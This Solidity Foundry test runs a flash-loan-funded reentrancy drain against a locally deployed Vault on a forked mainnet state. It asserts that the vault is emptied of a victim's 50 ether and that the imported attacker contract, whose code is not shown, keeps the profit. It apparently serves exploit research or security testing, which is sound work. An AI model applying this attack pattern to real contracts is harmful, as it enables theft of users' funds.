// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {Vault} from "../../src/Vault.sol";
import {IVault} from "../../src/interfaces/IVault.sol";
import {FlashLoanAttacker} from "../../src/attacks/FlashLoanAttacker.sol";

/// @notice Flash-loan amplified drain on a real mainnet state: the attacker
///         borrows WETH from Balancer free of charge, uses it to fund the
///         reentrancy position, drains the vault, repays inside the same
///         transaction, and keeps the profit with zero capital at risk.
///         Skips itself unless MAINNET_RPC_URL is set.
contract FlashLoanAmplifiedTest is Test {
    function setUp() public {
        string memory rpc = vm.envOr("MAINNET_RPC_URL", string(""));
        if (bytes(rpc).length == 0) {
            vm.skip(true);
            return;
        }
        vm.createSelectFork(rpc);
    }

    function test_FlashLoanFundedDrainWithZeroCapital() public {
        Vault vault = new Vault();

        address victim = makeAddr("victim");
        vm.deal(victim, 50 ether);
        vm.prank(victim);
        vault.deposit{value: 50 ether}();

        FlashLoanAttacker attacker = new FlashLoanAttacker(IVault(address(vault)), 10);
        attacker.run(200 ether);

        assertEq(address(vault).balance, 0, "vault not fully drained");
        assertApproxEqRel(attacker.profit(), 50 ether, 1e16, "unexpected profit");
    }
}
